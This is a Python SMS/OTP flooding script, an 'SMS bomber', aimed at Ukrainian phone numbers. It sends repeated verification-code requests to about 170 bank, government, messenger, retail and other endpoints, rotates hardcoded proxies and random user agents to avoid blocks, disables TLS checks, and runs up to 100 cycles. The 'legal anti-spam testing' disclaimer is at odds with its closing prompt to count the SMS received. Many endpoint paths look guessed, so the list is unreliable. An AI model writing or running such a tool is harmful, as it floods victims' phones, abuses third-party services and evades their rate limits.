import requests
import fake_useragent
import time
import os
import random
from concurrent.futures import ThreadPoolExecutor
from rich.console import Console
from rich.progress import track

console = Console()
ua = fake_useragent.UserAgent()

os.system('cls' if os.name == 'nt' else 'clear')

console.print('''[bold magenta]
                                                                                          ..-:.               
                                                                                        .:+@@=.               
                                                                                      .-*@@@+.                
         ..                                                                         .-#@@@@*.                 
        .=@%+..                                                                   .-%@@@@@*.                  
         .:*@@@*:. ..                                                          ..=@@@@@@@*.       ..          
    .+=:.  .=%@@@%==##-..                                                   ...+@@@@@@@%+.  ...-*#%=.         
    .-%@@#-..:#@@@@@@@@%+..                  . ...:=+*##%%%%%%%%%##*+-:......*@@@@@@@@#:.-+#%@@@@#-.          
   ...:#@@@%+::*@@@@@@@@@%=..             ..-+#%%%@@%%@*-+*-.=#==#@%%@@%%=:*@@@@@@@@@%#%@@@@@@@#-.            
  :**=-:+@@@@@*-+@@@@@@@@@@#*=.        .=*%@@#++**==*=:.-*-. .+*:.:+*===-*@@@@@@@@@@@@@@@@@@%+:.. .           
  .:*@@@##@@@@@@**@@@@@@@@@@@@#-.  .:+#%%%*-.=*=.:*+.  .++.   .*-. ..=-#@@@@@@@@@@@@@@@@@%+:.:-=+**-.         
    .:*@@@@@@@@@@@@@@@@@@@@@@@@@=..+#**#-..=#=..-#-.   -*-    .=*: .-%@@@@@@@@@@@@@@@@@@%#%@@@@@@#-.          
      .:#@@@@@@@@@@@@@@@@@@@@@@@@#-#:*...:#+...-#:     ++.     .+-+@@@@@@@@@@@@@@@@@@@@@@@@@@@@#-.            
 .=**+=::=@@@@@@@@@@@@@@@@@@@@@@@@@@%. .-%: ..-#:     .*+     .:*@@@@@@@@@@@@@@@@@@@@@@@@@@@%+:.              
...-%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%.+%..  :#:.     =*:   .:#@@@@@@@@@@@@@@@@@@@@@@@@@@@#-..:-=+*-          
    ..-%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%..   :*+      .=+.  =%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#-.          
      ..:*@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%...-#.      .++..+@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%+:.            
         .:*@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#-+::.      :+=. =@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@*=:.+*:            
           .-#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#..      -*-  .*@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%*=-:..+*-.          
            .:#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%:      =*.  .*@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%*+-.          
              :#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%-.:.  =*. .=@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%##*+-.-+:         
              .-%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#. .=*  :#@@@@@@@@@@@@@@@@@@@@@@@@@@%*=-..  .+=. :#+.        
               .-%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#=:=+ :#@@@@@@@@@@@@@@@@@@@@@@@@@@%=-:      =+:..=#-        
                .-%@@@@@@@@@@@@@@@@@@@@@@%#@@@@@@@@@@*:-#@@@@@@@@@@@@@@@@@@@@@@@@@@#.:+=      :*=. .*+.       
                  .:.....:+%@@@@@@@@@@@=.*@%*=::+#%%+-+@@@@@@@@@@@@@@@@@@@@@@@@@@@#. .=*.      ++.  =#:       
                 .+#:  :*- .:#@@@@@#:=%@@@@@@@@@@%#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%.   -*.      =+:  -%-.      
                 .**.  -*:   .-#+-+%@@@@@@@@@@@@@%#@@@@@@@@@@@@@@@@@@@%@@@@@@@@@%:    -*.      -*:  .%=.      
                 .*%***#%#**+:-*%@@@@@@%*@@@@@@@@@%@%@@%%@%#@@@@@@%@#:..:=*%@@@@+=****#%#******#%#***@=.      
                 .**...=*-.=*%@@@@@#@@%=.-%@@@@@@%%@@##@%#%%#*#%#%-:+#+:.   .::+*:....-*:......-*-...%=.      
                 .+*:  -*-*@@@%#****@@@@-.+@@@@@@@%@@@@%###%%@%#@=++-.-+*+++=---+#+.  -*.      =+:  :%=.      
                  =#-  :*-+=:.+:.::%@@@@-.*@@@@@@%@@@@@@@@%#%@%+=*=:-++==-::-=#-::.. .=*.     .++.  =%-       
                  :*+. .++:.::==-::%@@@%.+@@@@@%#@@@@@@@@@@@**#=..-*+-:.:-=+#--:     .++      .*=. .**:       
                  .+#:  -=+*:....:=..-=++@@@@@%*@@@@@@@@@@#+*-.+%+:..:+%#+--+#..    .:*-      -*-  :#=.       
                   :*=. .#=.     .@.     .+@@@@@@@@@@@@@@@@+.*+:..+%#=::%@@@@-:...:::-=+*=.  .++...**:        
                    =#-. -*:     .+*.    ..:%@@@@@@@@@@@@@@@*:.*#-. #@@@@@@@@@@@@@@@@@@@@*. .-*:  =%-         
                    .+#- .++:    ..@.    .:%.=@@@@@@@@@@@@@@@@*:#@@%#@@@@@@@@@@@@@@@@@@@@@#-:*=..-%=.         
                     .*#:..#=.     =#     .-..-#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#-*+..-#+.          
                      .*#: .#+.    .#+.  .-#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@*:..=#=.           
                       .=#=..*+.    .%-.-%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@*..+#-.            
                        .-+-..+*.    .=-%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@+:**:.             
                       ..-*#+-:-*-.  :@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@+==.               
                     ..:*@@@@@@@*=:-#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@*..                 
                     ..-#%%%@@@@@@@@@@@@@@@@@@@@@@%%%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@*:.                  
                      -=:.   .-*%@@@@@@@@@@@@@@@@%-.-#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@+.                    
                                 .%@%=@@@@@@@@@#.:- .+@@@@@@@@@@@@%+@@@@@@@@@@@@@@@@@@@+.                     
                                  .@%..%-*%:*#....:-.=@@@@@@@@@@@#@-*@@@@@@@@@@@@@@%%=.                       
                                 ..-.  .....++-#*=:.:::.+@@@@@@@@*-.:@@@@@@@%+:.-:...                         
                                             ..:-=*#%@@++@%+#%#@-++=::..::..                                  
                                                     ...+*:.-:.:....                                          
                                                       ::.                                                    
[/bold magenta]''')

console.print("[bold cyan]Тестируем все сервисы Украины на отправку SMS/OTP[/bold cyan]")
console.print("[yellow]Только для легального тестирования антиспам-фильтров![/yellow]\n")

# Ввод
number = console.input("[green]Номер (9 цифр, без +380): [/green]").strip()
full_number = "+380" + number

proxy_choice = console.input("[yellow]Прокси? (y/n): [/yellow]").lower()
proxies_list = []
if proxy_choice == 'y':
    # Большой список прокси (50+ бесплатных HTTP прокси на январь 2026)
    proxies_str = "154.3.236.202:3128,46.161.6.165:8080,89.58.55.33:80,89.58.57.45:80,188.40.57.101:80,162.223.90.144:80,190.116.28.148:80,47.74.157.194:80,89.111.140.35:10808,109.122.198.94:55166,94.141.123.95:24610,88.99.69.214:5033,142.132.165.124:41234,88.99.27.163:5093,142.132.139.242:5141,104.197.218.238:8080,85.192.63.178:777,91.84.102.184:14298,77.246.157.65:10808,91.107.246.209:1085,45.95.0.12:11693,200.174.198.32:8888,45.59.187.85:8080,103.82.135.154:8888,212.34.144.253:80,103.35.188.243:3128,192.145.31.78:1080,8.212.177.126:8080,95.163.153.116:44937,146.103.103.183:35854,5.129.239.246:12970,91.212.150.161:10967,144.31.12.141:13377,109.196.103.72:39192,89.110.100.11:37486,157.90.207.48:5122,147.45.73.0:18288,135.181.107.134:41241,94.159.110.237:11173,146.103.108.91:32374,88.201.183.109:10217,88.99.69.103:5022,5.35.45.16:47694,212.34.148.218:47649,195.133.40.89:47829,147.75.34.105:443,89.110.115.15:54941,138.124.3.78:41020,212.34.154.156:46662,78.29.37.165:8443,91.84.110.89:13657"
    proxies_list = [f"http://{p.strip()}" for p in proxies_str.split(',') if p.strip()]
    console.print(f"[green]Загружено {len(proxies_list)} прокси![/green]")
else:
    console.print("[yellow]Работаем без прокси[/yellow]")

cycles = int(console.input("[green]Круги (1–100): [/green]"))

# Полный список всех эндпоинтов из запроса пользователя
endpoints = [
    # Банки
    ("https://privat24.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Privat24"),
    ("https://api.monobank.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Monobank"),
    ("https://www.oschadbank.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Oschadbank"),
    ("https://myraif.raiffeisen.ua/api/auth/send-otp", "POST", "json", {"phone": full_number}, "Raiffeisen"),
    ("https://sensebank.com.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Sensebank"),
    ("https://ukrsibbank.com/api/auth/send-code", "POST", "json", {"phone": full_number}, "Ukrsibbank"),
    ("https://www.pumb.ua/api/register/send-sms", "POST", "json", {"phone": full_number}, "Pumb"),
    ("https://www.otpbank.com.ua/api/auth/send-otp", "POST", "json", {"phone": full_number}, "Otpbank"),
    ("https://credit-agricole.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Credit-Agricole"),
    ("https://www.ukrgasbank.com/api/auth/sms", "POST", "json", {"phone": full_number}, "Ukrgasbank"),
    ("https://www.eximb.com/api/auth/send-code", "POST", "json", {"phone": full_number}, "Eximb"),
    ("https://a-bank.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "A-Bank"),
    ("https://bankvostok.com.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "BankVostok"),
    ("https://idea-bank.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Idea-Bank"),
    ("https://kredobank.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Kredobank"),
    ("https://tascombank.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Tascombank"),
    ("https://www.pravex.com.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Pravex"),
    ("https://piraeusbank.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Piraeusbank"),
    ("https://procreditbank.com.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Procreditbank"),
    ("https://universalbank.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Universalbank"),
    ("https://bank.com.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Bank.com.ua"),
    ("https://mtb.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Mtb.ua"),
    ("https://accordbank.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Accordbank"),
    ("https://cld.com.ua/api/auth/verify", "POST", "json", {"phone": full_number}, "Cld.com.ua"),
    ("https://rwsbank.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Rwsbank"),

    # Платежки
    ("https://www.liqpay.ua/api/request", "POST", "json", {"action": "confirm_phone", "phone": full_number}, "Liqpay"),
    ("https://www.portmone.com.ua/r3/pm/", "POST", "data", {"phone": full_number}, "Portmone"),
    ("https://easypay.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Easypay"),
    ("https://www.ipay.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Ipay"),
    ("https://wayforpay.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Wayforpay"),
    ("https://fondy.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Fondy"),
    ("https://platon.ua/api/auth/verify", "POST", "json", {"phone": full_number}, "Platon"),
    ("https://ibox.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Ibox"),
    ("https://paymaster.ua/api/auth/send-otp", "POST", "json", {"phone": full_number}, "Paymaster"),
    ("https://www.mastercard.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Mastercard UA"),

    # Крипто
    ("https://whitebit.com/api/v4/public/auth/phone", "POST", "json", {"phone": full_number}, "Whitebit"),
    ("https://kuna.io/api/v3/auth/phone", "POST", "json", {"phone": full_number}, "Kuna"),

    # Гос
    ("https://diia.gov.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Diia"),
    ("https://cabinet.court.gov.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Court Cabinet"),
    ("https://portal.pfu.gov.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "PFU Portal"),
    ("https://cabinet.tax.gov.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Tax Cabinet"),
    ("https://e-driver.mvs.gov.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "e-Driver MVS"),
    ("https://osvita.diia.gov.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Osvita Diia"),
    ("https://business.diia.gov.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Business Diia"),
    ("https://ehealth.gov.ua/api/auth/verify", "POST", "json", {"phone": full_number}, "eHealth"),
    ("https://prozorro.gov.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Prozorro"),
    ("https://usr.minjust.gov.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "USR Minjust"),

    # Доставки
    ("https://novaposhta.ua/api/v2/auth/phone", "POST", "json", {"phone": full_number}, "Nova Poshta"),
    ("https://ukrposhta.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Ukrposhta"),
    ("https://meest.com/api/auth/otp", "POST", "json", {"phone": full_number}, "Meest"),
    ("https://justin.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Justin"),
    ("https://delivery-auto.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Delivery-Auto"),
    ("https://www.sat.ua/api/auth/verify", "POST", "json", {"phone": full_number}, "Sat.ua"),
    ("https://nexpress.com.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Nexpress"),
    ("https://ukr-courier.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Ukr-Courier"),

    # Такси и транспорт
    ("https://uklon.com.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Uklon"),
    ("https://bolt.eu/api/v1/phone/verify", "POST", "json", {"phone": full_number}, "Bolt"),
    ("https://www.uber.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Uber"),
    ("https://www.blablacar.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "BlaBlaCar"),
    ("https://booking.uz.gov.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Booking UZ"),
    ("https://www.eway.in.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Eway"),
    ("https://kyiv.digital/api/auth/otp", "POST", "json", {"phone": full_number}, "Kyiv Digital"),

    # Маркетплейсы
    ("https://rozetka.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Rozetka"),
    ("https://prom.ua/api/v1/auth/phone", "POST", "json", {"phone": full_number}, "Prom.ua"),
    ("https://www.olx.ua/api/v1/auth/phone", "POST", "json", {"phone": full_number}, "OLX.ua"),
    ("https://allo.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Allo.ua"),
    ("https://comfy.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Comfy.ua"),
    ("https://foxtrot.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Foxtrot.ua"),
    ("https://eldorado.ua/api/auth/code", "POST", "json", {"phone": full_number}, "Eldorado.ua"),
    ("https://kasta.ua/api/auth/code", "POST", "json", {"phone": full_number}, "Kasta.ua"),
    ("https://shafa.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Shafa.ua"),
    ("https://izi.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Izi.ua"),
    ("https://www.ria.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Ria.com"),
    ("https://auto.ria.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Auto.Ria"),
    ("https://dom.ria.com/api/auth/sms", "POST", "json", {"phone": full_number}, "Dom.Ria"),
    ("https://lun.ua/api/auth/code", "POST", "json", {"phone": full_number}, "Lun.ua"),
    ("https://kabanchik.ua/api/v1/auth/sms", "POST", "json", {"phone": full_number}, "Kabanchik.ua"),
    ("https://freelancehunt.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Freelancehunt"),

    # Супермаркеты
    ("https://shop.silpo.ua/api/auth/send-otp", "POST", "json", {"phone": full_number}, "Silpo Shop"),
    ("https://www.atbmarket.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Atbmarket"),
    ("https://novus.online/api/user/verify", "POST", "json", {"phone": full_number}, "Novus.online"),
    ("https://www.metro.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Metro.ua"),
    ("https://auchan.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Auchan.ua"),
    ("https://varus.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Varus.ua"),
    ("https://fozzyshop.ua/api/auth/sms", "POST", "json", {"phone": full_number}, "Fozzyshop"),
    ("https://zakaz.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Zakaz.ua"),

    # Косметика / Одежда / Техника
    ("https://eva.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Eva.ua"),
    ("https://www.watsons.ua/api/auth/sms", "POST", "json", {"phone": full_number}, "Watsons.ua"),
    ("https://epicentrk.ua/api/v1/auth/send-code", "POST", "json", {"phone": full_number}, "Epicentrk"),
    ("https://nl.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Nl.ua"),
    ("https://intertop.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Intertop.ua"),
    ("https://answear.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Answear.ua"),
    ("https://makeup.com.ua/api/v1/auth/send-code", "POST", "json", {"phone": full_number}, "Makeup.com.ua"),
    ("https://moyo.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Moyo.ua"),
    ("https://www.citrus.ua/api/auth/code", "POST", "json", {"phone": full_number}, "Citrus.ua"),
    ("https://stylus.ua/api/auth/sms", "POST", "json", {"phone": full_number}, "Stylus.ua"),
    ("https://exist.ua/api/auth/verify", "POST", "json", {"phone": full_number}, "Exist.ua"),
    ("https://avto.pro/api/auth/phone", "POST", "json", {"phone": full_number}, "Avto.pro"),

    # Аптеки
    ("https://tabletki.ua/api/auth/code", "POST", "json", {"phone": full_number}, "Tabletki.ua"),
    ("https://apteka911.ua/api/auth/sms", "POST", "json", {"phone": full_number}, "Apteka911.ua"),
    ("https://apteki.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Apteki.ua"),
    ("https://podorozhnyk.ua/api/auth/sms", "POST", "json", {"phone": full_number}, "Podorozhnyk.ua"),
    ("https://anc.ua/api/auth/code", "POST", "json", {"phone": full_number}, "Anc.ua"),
    ("https://add.ua/api/auth/verify", "POST", "json", {"phone": full_number}, "Add.ua"),
    ("https://apteka24.ua/api/auth/sms", "POST", "json", {"phone": full_number}, "Apteka24.ua"),
    ("https://liki24.com/api/auth/verify", "POST", "json", {"phone": full_number}, "Liki24.com"),
    ("https://medtechnika.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Medtechnika.com.ua"),
    ("https://helsi.me/api/healthy/v2/accounts/login", "POST", "json", {"phone": number}, "Helsi.me"),
    ("https://doctor24.ua/api/auth/sms", "POST", "json", {"phone": full_number}, "Doctor24.ua"),
    ("https://synevo.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Synevo.ua"),
    ("https://dila.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Dila.ua"),
    ("https://dobrobut.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Dobrobut.com"),
    ("https://medikom.ua/api/auth/sms", "POST", "json", {"phone": full_number}, "Medikom.ua"),

    # Доставка еды
    ("https://glovoapp.com/api/v2/auth/phone", "POST", "json", {"phoneNumber": full_number}, "Glovoapp.com"),
    ("https://bolt.eu/api/v1/phone/verify", "POST", "json", {"phone": full_number}, "Bolt Food"),
    ("https://rocket.ua/api/v1/auth/phone", "POST", "json", {"phone": full_number}, "Rocket.ua"),

    # Фастфуд
    ("https://mcdonalds.ua/api/auth/send-otp", "POST", "json", {"phone": full_number}, "Mcdonalds.ua"),
    ("https://pizzaday.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Pizzaday.ua"),
    ("https://www.dominos.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Dominos.ua"),
    ("https://kfc-ukraine.com/api/auth/otp", "POST", "json", {"phone": full_number}, "Kfc-Ukraine.com"),

    # Кино / Билеты
    ("https://concert.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Concert.ua"),
    ("https://karabas.com/api/auth/send-code", "POST", "json", {"phone": full_number}, "Karabas.com"),
    ("https://kontramarka.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Kontramarka.ua"),
    ("https://multiplex.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Multiplex.ua"),
    ("https://planetakino.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Planetakino.ua"),
    ("https://tickets.ua/api/auth/verify", "POST", "json", {"phone": full_number}, "Tickets.ua"),

    # Авиа / Работа / Образование
    ("https://skyup.aero/api/auth/phone", "POST", "json", {"phone": full_number}, "Skyup.aero"),
    ("https://www.work.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Work.ua"),
    ("https://robota.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Robota.ua"),
    ("https://djinni.co/api/auth/otp", "POST", "json", {"phone": full_number}, "Djinni.co"),
    ("https://prometheus.org.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Prometheus.org.ua"),
    ("https://ed-era.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Ed-Era.com"),

    # Телеком
    ("https://kyivstar.ua/api/auth/otp", "POST", "json", {"msisdn": full_number}, "Kyivstar.ua"),
    ("https://www.vodafone.ua/api/auth/send-sms", "POST", "json", {"number": number}, "Vodafone.ua"),
    ("https://www.lifecell.ua/api/auth/code", "POST", "json", {"phone": full_number}, "Lifecell.ua"),

    # Коммуналка
    ("https://yasno.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Yasno.com.ua"),
    ("https://vodokanal.kiev.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Vodokanal.kiev.ua"),
    ("https://gas.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Gas.ua"),
    ("https://dtek.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Dtek.com"),
    ("https://oplatacom.com/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Oplatacom.com"),

    # Мессенджеры
    ("https://my.telegram.org/auth/send_password", "POST", "data", {"phone": full_number}, "Telegram"),
    ("https://www.viber.com/api/auth/phone", "POST", "json", {"phone": full_number}, "Viber"),
    ("https://www.whatsapp.com/api/auth/verify", "POST", "json", {"phone": number}, "Whatsapp"),
    ("https://www.facebook.com/api/otf/v1/send_verification_code", "POST", "json", {"phone_number": full_number, "method": "sms"}, "Facebook"),
    ("https://www.instagram.com/api/v1/accounts/send_recovery_code/", "POST", "json", {"phone_number": full_number}, "Instagram"),

    # Страхование
    ("https://arx.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Arx.com.ua"),
    ("https://uniqa.ua/api/auth/send-otp", "POST", "json", {"phone": full_number}, "Uniqa.ua"),
    ("https://pzu.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Pzu.com.ua"),
    ("https://ingo.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Ingo.ua"),
    ("https://tas-insurance.com.ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Tas-Insurance"),

    # Другие
    ("https://www.olx.ua/api/v1/auth/phone", "POST", "json", {"phone": full_number}, "Olx.ua/uslugi"),
    ("https://ligazakon.net/api/auth/phone", "POST", "json", {"phone": full_number}, "Ligazakon.net"),
    ("https://crafta.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Crafta.ua"),
    ("https://zakupki.prom.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Zakupki.prom.ua"),
    ("https://bigl.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Bigl.ua"),
    ("https://www.yakaboo.ua/api/auth/verify", "POST", "json", {"phone": full_number}, "Yakaboo.ua"),
    ("https://book24.ua/api/auth/code", "POST", "json", {"phone": full_number}, "Book24.ua"),
    ("https://brain.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Brain.com.ua"),
    ("https://www.itbox.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Itbox.ua"),
    ("https://md-fashion.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Md-Fashion.ua"),
    ("https://rozetkapay.com.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Rozetkapay.com.ua"),
    ("https://joinposter.com/ua/api/auth/send-code", "POST", "json", {"phone": full_number}, "Joinposter.com"),
    ("https://sportlife.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "Sportlife.ua"),
    ("https://smartass.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Smartass.ua"),
    ("https://finance.hotline.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Finance.hotline.ua"),
    ("https://hotline.ua/api/auth/code", "POST", "json", {"phone": full_number}, "Hotline.ua"),
    ("https://price.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Price.ua"),
    ("https://u24.gov.ua/api/auth/send-sms", "POST", "json", {"phone": full_number}, "U24.gov.ua"),
    ("https://send.monobank.ua/api/auth/phone", "POST", "json", {"phone": full_number}, "Send.monobank.ua"),
    ("https://petition.president.gov.ua/api/auth/otp", "POST", "json", {"phone": full_number}, "Petition.president.gov.ua"),
]

console.print(f"\n[bold blue]Всего эндпоинтов: {len(endpoints)}[/bold blue]")
console.print(f"Тестируем → {full_number}\n")

def send_request(ep):
    url, method, payload_type, payload, name = ep
    headers = {
        "User-Agent": ua.random,  # Разные юзерагенты для каждого запроса
        "Accept": "application/json",
        "Referer": "https://www.google.com/",
        "Origin": "https://www.google.com",
        "Content-Type": "application/json" if payload_type == "json" else "application/x-www-form-urlencoded",
    }
    proxies = None
    if proxies_list:
        proxy = random.choice(proxies_list)
        proxies = {"http": proxy, "https": proxy}
    try:
        if method.upper() == "POST":
            if payload_type == "json":
                r = requests.post(url, json=payload, headers=headers, proxies=proxies, timeout=12, verify=False)
            else:
                r = requests.post(url, data=payload, headers=headers, proxies=proxies, timeout=12, verify=False)
        else:
            r = requests.get(url, params=payload, headers=headers, proxies=proxies, timeout=12, verify=False)

        status = r.status_code
        if 200 <= status < 300:
            console.print(f"[green][+] {name} → OK ({status})[/green]")
            return True
        else:
            console.print(f"[red][-] {name} → FAIL ({status})[/red]")
            return False
    except Exception as e:
        console.print(f"[yellow][-] {name} → ERROR ({str(e)})[/yellow]")
        return False

for _ in track(range(cycles), description="Циклы"):
    random.shuffle(endpoints)
    with ThreadPoolExecutor(max_workers=5) as executor:
        executor.map(send_request, endpoints)
    time.sleep(random.uniform(3.0, 7.5))  # задержка между кругами

console.print("\n[bold green]Готово![/bold green]")
console.print("[magenta]Проверь, сколько SMS пришло![/magenta]")